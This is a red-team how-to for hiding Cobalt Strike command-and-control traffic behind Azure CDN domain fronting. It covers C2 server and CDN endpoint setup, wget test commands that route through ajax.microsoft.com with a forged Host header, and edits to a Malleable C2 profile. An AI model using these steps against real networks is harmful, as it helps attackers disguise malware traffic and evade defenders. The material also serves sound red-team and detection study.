# Domain Fronting via Azure Edge

Domain fronting via Azure Edge is now detected by Microsoft and will result in your account being banned:

<https://www.microsoft.com/security/blog/2021/03/26/securing-our-approach-to-domain-fronting-within-azure/>

- [Identifying Frontable Domains](#DomainFrontingviaAzureEdge-IdentifyingFrontableDomains)
- [C2 Server / Proxy Setup](#DomainFrontingviaAzureEdge-C2Server/ProxySetup)
- [Distribution Setup](#DomainFrontingviaAzureEdge-DistributionSetup)
- [Distribution Caching and Geo Restrictions](#DomainFrontingviaAzureEdge-DistributionCachingandGeoRestrictions)
- [Testing](#DomainFrontingviaAzureEdge-Testing)
- [Cobalt Strike Listener Setup](#DomainFrontingviaAzureEdge-CobaltStrikeListenerSetup)

# Identifying Frontable Domains

Domains frontable via Azure Edge have a CNAME DNS record that points to \*.azureedge.net (e.g. download.tvnz.co.nz.edgesuite.net).

- <https://github.com/vysec/DomainFrontingLists/blob/master/Azure.txt>
- <https://censys.io/certificates?q=parsed.names:%20azureedge.net>

# C2 Server / Proxy Setup

1. Launch a Linux system
2. Register a domain and point the domain's A record to the c2 server IP address, e.g. yourc2domain.com
3. Install a web server sudo apt install nginx
4. Create some test content  sudo echo lulz > /etc/www/html/test.txt
5. Create a SSL certificate and deploy it so you can implement HTTPS properly.

# Distribution Setup

1. Login to the Azure Portal and browse to the CDN profiles area.
2. Select "Add".
3. Enter a Name that makes sense.
4. Select "Pay-As-You-Go" as the Subscription Type
5. Select "Standard Verizon" as the Pricing Tier. Some people have claimed other options don't always play nice with domain fronting.
6. Check the ""Create a new CDN endpoint now" box, to show the endpoint options.
7. Enter a "CDN endpoint name" that is not obviously malicious (this will be the host header used in your C2 requests).
8. Selected "Custom origin" from the dropdown menu.
9. Enter your C2 domain you have configured on your proxy host in the "Origin hostname" field.

![](e6ea0cbb1a5bb9305501e021d6cf991e41d0bb4494f82b4bd1313850d11deffa)

# Distribution Caching and Geo Restrictions

1. Click on the newly created CDN Profile in "CDN Profiles".
2. Click the endpoint under "EndPoints"
3. Select "Caching rules" from the left hand menu.
4. Ensure you select "Bypass cache" and "Bypass caching for query strings" from the drop down menus.

![](930de0ff0049d3c906c1da33081415295829be137eb5e11651f5b893ed7efd04)

1. Select "Geo-filtering" from the left hand menu.
2. Create a new rule setting the "Path" to "/", "Action" to "Allow", and check the "Country Codes" to your desired countries from the drop down menu.

![](d24e6b293c89f4d9b911ffddbe80406c318156675dca72a8bd5721d087eee194)

# Testing

1. Check that you can access the test file directly from your c2 server:

   ```
   wget -O - http://yourc2domain.com/test.txt
   ```
2. Check that you can access the test file via the Azure Edge domain name

   ```
   wget -O - http://blahblahblah.azureedge.net/test.txt  
   wget -O - https://blahblahblah.azureedge.net/test.txt
   ```
3. Check that you can access the test file via domain fronting through another domain fronted by Azure Edge

   ```
   wget -O - http://ajax.microsoft.com/test.txt --header "Host: blahblahblah.azureedge.net"   
   wget -O - https://ajax.microsoft.com/test.txt --header "Host: blahblahblah.azureedge.net"
   ```

# Cobalt Strike Listener Setup

Note that Cobalt Strike currently cannot stage via domain fronting. So while the C2 traffic will go via domain fronting you need a reachable HTTP/HTTPS address for staging.

1. Modify your Malleable C2 profile to add the host header needed for both the http-get and http-post directives to redirect traffic to your C2 environment (e.g. blahblahblah.azureedge.net)

   ```
   http-get {
       ...other stuff...
       client {
              ...other stuff...
              header "Host" "blahblahblah.azureedge.net";
              ...other stuff...
       }
    ...other stuff...
    }
   ```

   ```
    http-post {
       ...other stuff...
       client {
              ...other stuff...
              header "Host" "blahblahblah.azureedge.net";
              ...other stuff...
       }
    ...other stuff...
    }
   ```
2. Create a reverse\_http or reverse\_https listener with the Host and Port settings set to a domain that points to your team server WITHOUT domain fronting (e.g. your [blahblahblah.azureedge.net](http://blahblahblah.azureedge.net) or a normal HTTP/HTTPS redirector).
3. Click Save
4. Enter the domains you want to domain front through as a comma separated list in popup window (Cobalt Strike will randomly use all the domains you specify)